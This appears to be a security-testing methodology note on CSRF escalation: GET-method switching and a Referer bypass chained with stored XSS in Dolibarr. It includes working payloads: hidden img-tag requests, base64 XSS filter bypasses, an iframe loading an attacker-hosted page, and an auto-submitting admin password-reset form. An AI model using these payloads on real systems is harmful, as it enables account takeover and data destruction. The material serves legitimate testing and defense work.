# CSRF Escalation: POST-to-GET Method Switch and Stored XSS Bypass

Two CSRF escalation techniques: converting POST-only CSRF to GET-based by switching HTTP method, and bypassing Referer-based CSRF protection by chaining with stored XSS (CVE-2019-15062 in Dolibarr CRM).

## Indicators

**POST-to-GET escalation:**
- State-changing POST endpoint also responds to GET requests
- No CSRF token or SameSite cookie restriction on either method

**XSS-to-Referer bypass:**
- Application validates `Referer` header as its sole CSRF mitigation
- Stored XSS exists anywhere admin or privileged user will render
- CSRF target endpoint does not require unpredictable token — only that request originates from application's domain

## Exploitation Methodology

### Case 1: POST-to-GET Method Switch

1. Identify state-changing POST endpoint (e.g., `POST /records/delete`).
2. In Caido Replay, convert to GET.
3. Send GET request. If server performs action and returns success, endpoint accepts GET.
4. Build GET-based CSRF PoC using zero-size `<img>` tags — no user interaction required.

### Case 2: Referrer-Based CSRF Bypass via Stored XSS

1. Identify CSRF target validates `Referer` header (without Referer → 403).
2. Find stored XSS injection point visible to victim in application's own domain.
3. Inject XSS payload that loads attacker-controlled iframe. Iframe contains CSRF form HTML.
4. When victim renders page with XSS, iframe auto-submits CSRF form. Because script runs on legitimate domain, `Referer` header is application's own origin — satisfying Referer check.

## Example Requests

### Case 1: GET-Based CSRF via Method Switch

**Original POST:**
```
POST /transaction/report/delete HTTP/1.1
Content-Type: application/x-www-form-urlencoded

numberId=1001
```

**PoC:**
```html
<html>
<body>
  <img src="https://target.example.com/transaction/report/delete?numberId=1001" width="0" height="0" border="0">
  <img src="https://target.example.com/transaction/report/delete?numberId=1002" width="0" height="0" border="0">
  <img src="https://target.example.com/transaction/report/delete?numberId=1003" width="0" height="0" border="0">
</body>
</html>
```

### Case 2: Stored XSS to Referer Bypass (Dolibarr CVE-2019-15062)

**Step 1 — Inject stored XSS using `<object>` tag (bypasses filters blocking `<script>`, `<img onerror>`, `<svg onload>`):**

```html
<object data=data:text/html;base64,PHN2Zy9vbmxvYWQ9YWxlcnQoIlhTUyIpPg==>
```

**Step 2 — Embed iframe pointing to attacker-hosted CSRF page:**

```html
</td></tr><object data=data:text/html;base64,PGlmcmFtZSBzcmM9Imh0dHBzOi8vYXR0YWNrZXIuZXhhbXBsZS5jb20vY3NyZi5odG1sIj48L2lmcmFtZT4=><tr><td>
```

**Step 3 — CSRF HTML (`csrf.html`) auto-submits password change form:**

```html
<form id="hidden_form" action="https://target.example.com/user/card.php" method="POST">
  <input name="action" value="update">
  <input name="id" value="1">
  <input name="admin" value="1">
  <input name="password" value="NewPassword123!">
</form>
<script>document.getElementById('hidden_form').submit();</script>
```

**Step 4 — Resulting forged POST:**

```
POST /user/card.php HTTP/1.1
Host: target.example.com
Cookie: session=<admin_session>
Referer: https://target.example.com/admin/linked-files  <!-- legitimate Referer — passes validation -->
Content-Type: application/x-www-form-urlencoded

action=update&id=1&admin=1&password=NewPassword123!
```

## Key Takeaways

- Always test POST-only CSRF endpoints by switching to GET — many frameworks handle both methods on same handler.
- GET-based CSRF removes JS requirement, enabling attacks via `<img>` tags embedded in emails or any HTML-rendering context.
- Referer-based CSRF validation bypassable whenever stored XSS exists anywhere in application.
- `<object data=data:text/html;base64,...>` is reliable XSS filter bypass for applications blocking `<script>`, `<img onerror>`, and `<svg onload>`.
- Always verify whether password change endpoint requires current password — if not, CSRF → password change → ATO is single-step chain (P2).
- Client-side `disabled` HTML attributes are not server-side controls.
